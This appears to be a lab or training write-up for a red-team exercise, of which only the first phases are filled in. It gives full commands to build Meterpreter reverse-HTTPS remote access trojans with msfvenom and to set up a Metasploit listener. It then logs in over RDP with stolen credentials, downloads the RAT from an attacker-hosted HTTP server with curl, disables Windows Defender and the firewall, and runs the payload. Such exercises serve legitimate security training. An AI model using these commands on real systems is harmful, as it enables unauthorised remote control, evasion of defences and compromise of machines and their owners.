### Executive Summary

# Phase 0: Rat Development
* Create 2 RATs using msfvenom's reverse https:
```
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=<KALI_IP> LPORT=12443 -f exe -o ~/Desktop/rat1.exe
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=<KALI_IP> LPORT=13443 -f exe -o ~/Desktop/rat2.exe
```
* Setup a listener:
```
msfconsole -q

use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_https
set LHOST 10.0.17.39
set LPORT 12443
set ExitOnSession false
set SessionCommunicationTimeout 0
exploit -j
```
### Justification Table
**parameter** | **value** | **explanation**
|-|-|-|
payload | windows/x64/meterpreter/reverse_https | matches payload created
LHOST | 10.0.17.39 | matches LHOST set in rat executable 
LPORT| 12443 | matches LPORT set in rat executable 
ExitOnSession | false | Keeps listener active after establishing a connection
SessionCommunicationTimeout | 0 | Prevents Metasploit from automatically killing idle sessions
exploit -j | background job | keeps msfconsole usable while waiting for callback

# Phase 1: Initial Access and Payload Development Development
## Option B: Darknet Credential Simulation
### Authentication
Use stolen credentials in a RDP session to access the windows machine.
```
xfreerdp3 /u:champuser /p:<PASSWORD> /v:<WINDOWS_IP>:3389 /cert:ignore /dynamic-resolution
```

### Payload Deployment
Host a server on kali to begin transfer process.
```
python3 -m http.server 8000
```
In RDP, curl the RAT.
```
curl.exe http://10.0.17.39:8000/rat1.exe -o C:\Users\champuser\rat1.exe
```
Confirm download.
```
dir C:\Users\champuser\rat1.exe
```

### Execution
Disable defender and firewall.
```
powershell -Command "Set-MpPreference -DisableRealtimeMonitoring $true"
powershell -Command "Set-NetFirewallProfile -All -Enabled False"
```
Execute the RAT
```
C:\Users\champuser\rat1.exe
```
### Verification 
Confirm session activated
```
sessions -l
sessions -i 1
getuid
```

# Phase 2: Host Enumeration and Data Staging
# Phase 3: Non-Standard Exfiltration
# Phase 4: Local Privilege Escalation
# Phase 5: Log Analysis and Detection Evasion Review
